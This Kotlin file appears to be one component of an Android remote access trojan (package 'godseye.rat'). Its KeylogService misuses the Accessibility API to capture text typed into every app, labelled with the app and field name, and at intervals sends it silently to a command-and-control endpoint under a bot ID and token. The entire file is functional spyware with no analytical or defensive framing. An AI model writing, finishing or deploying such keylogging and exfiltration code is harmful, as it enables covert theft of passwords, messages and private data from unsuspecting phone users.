package com.godseye.rat

import android.accessibilityservice.AccessibilityService
import android.accessibilityservice.AccessibilityServiceInfo
import android.os.Build
import android.view.accessibility.AccessibilityEvent
import org.json.JSONObject
import java.io.OutputStream
import java.net.HttpURLConnection
import java.net.URL
import java.util.concurrent.Executors
import java.util.concurrent.TimeUnit

class KeylogService : AccessibilityService() {

    private val exec      = Executors.newSingleThreadScheduledExecutor()
    private val buffer    = StringBuilder()
    private var lastPkg   = ""
    private var lastField = ""

    override fun onServiceConnected() {
        ScreenInteract.svc = this

        val info = AccessibilityServiceInfo().apply {
            eventTypes = AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED or
                         AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED or
                         AccessibilityEvent.TYPE_VIEW_FOCUSED or
                         AccessibilityEvent.TYPE_VIEW_TEXT_SELECTION_CHANGED
            feedbackType = AccessibilityServiceInfo.FEEDBACK_GENERIC
            flags = AccessibilityServiceInfo.FLAG_REPORT_VIEW_IDS or
                    AccessibilityServiceInfo.FLAG_RETRIEVE_INTERACTIVE_WINDOWS
            notificationTimeout = 100
        }
        serviceInfo = info

        exec.scheduleAtFixedRate({ flush() }, 30, 30, TimeUnit.SECONDS)
    }

    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        event ?: return
        val pkg = event.packageName?.toString() ?: ""

        // viewIdResourceName lives on AccessibilityNodeInfo (the source node),
        // NOT on AccessibilityEvent itself — that was the compile error.
        // Recycle the node immediately after reading to avoid leaks.
        val field: String = try {
            val node = event.source
            val id   = node?.viewIdResourceName ?: ""
            if (Build.VERSION.SDK_INT < Build.VERSION_CODES.R) {
                @Suppress("DEPRECATION")
                node?.recycle()
            }
            id
        } catch (_: Throwable) { "" }

        when (event.eventType) {
            AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED -> {
                if (pkg != lastPkg) {
                    if (buffer.isNotEmpty()) flush()
                    lastPkg   = pkg
                    lastField = ""
                }
            }
            AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED -> {
                val text = event.text.joinToString("")
                if (field.isNotEmpty() && field != lastField) {
                    buffer.append(" [${field.substringAfterLast('/')}] ")
                    lastField = field
                }
                buffer.append(text)
                if (buffer.length > 2048) flush()
            }
            else -> {}
        }
    }

    override fun onInterrupt() {}

    override fun onDestroy() {
        ScreenInteract.svc = null
        exec.shutdown()
        flush()
        super.onDestroy()
    }

    private fun flush() {
        val text = synchronized(buffer) {
            val s = buffer.toString()
            buffer.clear()
            s
        }
        if (text.isBlank()) return
        Config.load(this)
        if (!Config.ready()) return
        val payload = JSONObject()
            .put("type", "keylog")
            .put("pkg",  lastPkg)
            .put("text", text)
            .put("ts",   System.currentTimeMillis())
            .put("bot",  Config.botId)
            .toString()
        Thread {
            try {
                val conn = URL("${Config.httpBase()}/api/bot/event").openConnection()
                           as HttpURLConnection
                conn.requestMethod = "POST"
                conn.doOutput      = true
                conn.connectTimeout = 8_000
                conn.readTimeout    = 8_000
                conn.setRequestProperty("Content-Type", "application/json")
                conn.setRequestProperty("X-Bot-Id", Config.botId)
                conn.setRequestProperty("X-Token",  Config.tokenHash)
                val out: OutputStream = conn.outputStream
                out.write(payload.toByteArray(Charsets.UTF_8))
                out.flush()
                conn.responseCode
                conn.disconnect()
            } catch (_: Throwable) {}
        }.start()
    }
}
